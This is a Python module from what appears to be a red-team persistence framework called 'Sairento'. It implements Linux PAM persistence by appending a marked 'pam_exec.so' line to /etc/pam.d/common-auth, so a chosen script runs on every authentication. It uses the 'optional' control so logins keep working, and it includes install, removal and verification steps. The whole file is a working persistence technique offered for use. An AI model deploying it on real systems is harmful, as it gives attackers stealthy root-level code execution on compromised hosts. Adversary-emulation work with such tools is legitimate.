"""Linux PAM exec-module persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param
from ...core.models import FileStep, Param, RemoveBlockStep, ShellStep, Step

DEBIAN_AUTH = "/etc/pam.d/common-auth"


class PamExecTechnique(SairentoTechnique):
    id = "linux-pam"
    name = "PAM exec module (root)"
    platform = "linux"
    privilege = "root"
    difficulty = 3
    summary = (
        "Adds a marked block to a PAM config running the payload via pam_exec.so on every "
        "authentication. 'optional' control keeps logins working if the payload fails; "
        "default file is Debian/Ubuntu common-auth (RHEL: system-auth or password-auth)."
    )
    params = [
        name_param(),
        Param(
            "payload",
            "Script path",
            default="/tmp/sairento-pam.sh",
            help="Absolute path to the script pam_exec runs (single token, no spaces)",
            required=True,
        ),
        Param(
            "pam_file",
            "PAM config file",
            default=DEBIAN_AUTH,
            help="Target PAM file, e.g. /etc/pam.d/common-auth, /etc/pam.d/system-auth",
            required=True,
            identity=True,
        ),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        payload = params.get("payload", "") or ""
        if any(ch in payload for ch in ('"', "'", "\n", "\r", " ", "\t")):
            errors.append("parameter 'payload' must be a single path without spaces or quotes")
        elif payload and not payload.startswith("/"):
            errors.append("parameter 'payload' must be an absolute script path")
        pam_file = params.get("pam_file", "") or ""
        if any(ch in pam_file for ch in ('"', "\n", "\r")):
            errors.append("parameter 'pam_file' must not contain quotes or newlines")
        return errors

    def _markers(self, name: str):
        return f"# >>> sairento:{name} >>>", f"# <<< sairento:{name} <<<"

    def install_steps(self, ctx, params) -> List[Step]:
        name = params["name"].strip()
        start, end = self._markers(name)
        pam_file = params["pam_file"].strip()
        block = f"\n{start}\nauth optional pam_exec.so {params['payload'].strip()}\n{end}\n"
        return [
            RemoveBlockStep(pam_file, start, end, "Remove previous block if present"),
            FileStep(pam_file, block, "Append marked PAM block", append=True),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        name = params["name"].strip()
        start, end = self._markers(name)
        return [
            RemoveBlockStep(params["pam_file"].strip(), start, end, "Remove PAM block")
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        name = params["name"].strip()
        start, _ = self._markers(name)
        return [
            ShellStep(
                f'grep -F -- "{start}" "{params["pam_file"].strip()}" >/dev/null 2>&1',
                "Check marker present in PAM config",
            )
        ]